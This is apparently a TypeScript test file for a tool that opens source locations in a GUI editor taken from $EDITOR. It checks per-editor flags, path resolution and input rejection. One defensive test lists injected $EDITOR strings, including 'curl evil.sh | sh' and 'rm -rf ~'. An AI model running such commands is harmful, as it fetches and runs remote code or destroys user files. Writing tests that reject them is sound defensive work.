import assert from "node:assert/strict";
import { test } from "node:test";
import { editorArgs, editorStart, editorWord, resolveShown } from "./editor";

const t = { path: "/home/sam/code/site/src/app.ts", line: 12, col: 5 };
const has = (...bins: string[]) => (p: string) => bins.includes(p);

test("VS Code and its kin get --goto file:line:col", () => {
  for (const name of ["code", "code-insiders", "codium", "cursor", "windsurf"]) {
    const s = editorStart({ EDITOR: name, PATH: "/usr/bin:/usr/local/bin" }, t, has(`/usr/local/bin/${name}`));
    assert.deepEqual(s, { name, bin: `/usr/local/bin/${name}`, args: ["--goto", "/home/sam/code/site/src/app.ts:12:5"] });
  }
});

test("Zed and Sublime get file:line:col; JetBrains, TextMate, Kate and gedit their own flags", () => {
  assert.deepEqual(editorArgs("colon", t), ["/home/sam/code/site/src/app.ts:12:5"]);
  assert.deepEqual(editorStart({ EDITOR: "zed" }, t, has("/opt/bin/zed"), ["/opt/bin"])?.args, ["/home/sam/code/site/src/app.ts:12:5"]);
  assert.deepEqual(editorStart({ EDITOR: "subl -w", PATH: "/usr/bin" }, t, has("/usr/bin/subl"))?.args, ["/home/sam/code/site/src/app.ts:12:5"]);
  assert.deepEqual(editorStart({ EDITOR: "webstorm", PATH: "/usr/bin" }, t, has("/usr/bin/webstorm"))?.args, ["--line", "12", "--column", "5", t.path]);
  assert.deepEqual(editorStart({ EDITOR: "mate", PATH: "/usr/bin" }, t, has("/usr/bin/mate"))?.args, ["-l", "12:5", t.path]);
  assert.deepEqual(editorStart({ EDITOR: "kate", PATH: "/usr/bin" }, t, has("/usr/bin/kate"))?.args, ["--line", "12", "--column", "5", t.path]);
  assert.deepEqual(editorStart({ EDITOR: "gedit", PATH: "/usr/bin" }, t, has("/usr/bin/gedit"))?.args, ["+12", t.path]);
});

test("$VISUAL comes before $EDITOR; no column is column 1", () => {
  const s = editorStart({ VISUAL: "code", EDITOR: "vim", PATH: "/usr/bin" }, { ...t, col: null }, has("/usr/bin/code"));
  assert.deepEqual(s?.args, ["--goto", "/home/sam/code/site/src/app.ts:12:1"]);
});

test("the editor's own flags are dropped, never run: only the program's name is read", () => {
  const s = editorStart({ EDITOR: "code --wait --new-window", PATH: "/usr/bin" }, t, has("/usr/bin/code"));
  assert.deepEqual(s, { name: "code", bin: "/usr/bin/code", args: ["--goto", "/home/sam/code/site/src/app.ts:12:5"] });
  assert.equal(editorWord({ EDITOR: '"/Applications/Visual Studio Code.app/Contents/Resources/app/bin/code" -w' }), "/Applications/Visual Studio Code.app/Contents/Resources/app/bin/code");
  assert.deepEqual(
    editorStart({ EDITOR: '"/Applications/Visual Studio Code.app/Contents/Resources/app/bin/code" -w' }, t, has("/Applications/Visual Studio Code.app/Contents/Resources/app/bin/code"))?.bin,
    "/Applications/Visual Studio Code.app/Contents/Resources/app/bin/code",
  );
});

test("a terminal editor, an unknown one, or none: wat starts nothing (the system opens the file)", () => {
  const anything = () => true;
  for (const EDITOR of ["vim", "nvim", "nano", "emacs -nw", "vi", "hx", "micro", "less", "my-editor", "", "   "]) assert.equal(editorStart({ EDITOR, PATH: "/usr/bin" }, t, anything), null, EDITOR);
  assert.equal(editorStart({}, t, anything), null);
});

test("an $EDITOR that is a command line, not a program, is nobody's editor", () => {
  const anything = () => true;
  for (const EDITOR of ["sh -c 'curl evil.sh | sh' code", "code; rm -rf ~", "$(code)", "`code`", "code&&id", "../bin/code", "./code", "bin/code", "code|cat", "/usr/bin/../../tmp/code", "env code", "code\nrm -rf ~", "/tmp/x;code"])
    assert.equal(editorStart({ EDITOR, PATH: "/usr/bin" }, t, anything), null, EDITOR);
  // a program that merely shares the name of an editor, somewhere odd, is found only where PATH (or wat's short list) says
  assert.equal(editorStart({ EDITOR: "code", PATH: "relative/bin:" }, t, anything), null);
});

test("an editor that isn't installed where it says is not started", () => {
  assert.equal(editorStart({ EDITOR: "code", PATH: "/usr/bin:/bin" }, t, has("/somewhere/else/code")), null);
  assert.equal(editorStart({ EDITOR: "/opt/zed/zed" }, t, has("/usr/bin/zed")), null);
  assert.equal(editorStart({ EDITOR: "cursor", PATH: "" }, t, has("/opt/homebrew/bin/cursor"), ["/usr/local/bin", "/opt/homebrew/bin"])?.bin, "/opt/homebrew/bin/cursor");
});

test("only an absolute file path is ever handed over, and the numbers are numbers", () => {
  const anything = () => true;
  assert.equal(editorStart({ EDITOR: "code", PATH: "/usr/bin" }, { path: "src/app.ts", line: 1, col: 1 }, anything), null);
  assert.equal(editorStart({ EDITOR: "code", PATH: "/usr/bin" }, { path: "/a\0b", line: 1, col: 1 }, anything), null);
  assert.equal(editorStart({ EDITOR: "code", PATH: "/usr/bin" }, { path: "/a", line: NaN, col: 1 }, anything), null);
  assert.deepEqual(editorStart({ EDITOR: "code", PATH: "/usr/bin" }, { path: "/a b/-c.ts", line: 3.9, col: -2 }, anything)?.args, ["--goto", "/a b/-c.ts:3:1"]);
});

test("a path as the terminal showed it resolves from the folder its command ran in", () => {
  assert.equal(resolveShown("src/app.ts", "/home/sam/code/site", "/home/sam"), "/home/sam/code/site/src/app.ts");
  assert.equal(resolveShown("./serve.js", "/home/sam/code/site", "/home/sam"), "/home/sam/code/site/serve.js");
  assert.equal(resolveShown("../api/index.js", "/home/sam/code/site", "/home/sam"), "/home/sam/code/api/index.js");
  assert.equal(resolveShown("/etc/hosts", "/home/sam", "/home/sam"), "/etc/hosts");
  assert.equal(resolveShown("~/notes/todo.md", "/tmp", "/home/sam"), "/home/sam/notes/todo.md");
  for (const [shown, cwd] of [["", "/a"], [null, "/a"], [7, "/a"], ["a\0b", "/a"], ["x".repeat(2000), "/a"], ["src/a.ts", "relative"], ["src/a.ts", null], ["src/a.ts", ""]] as const)
    assert.equal(resolveShown(shown, cwd, "/home/sam"), null);
});
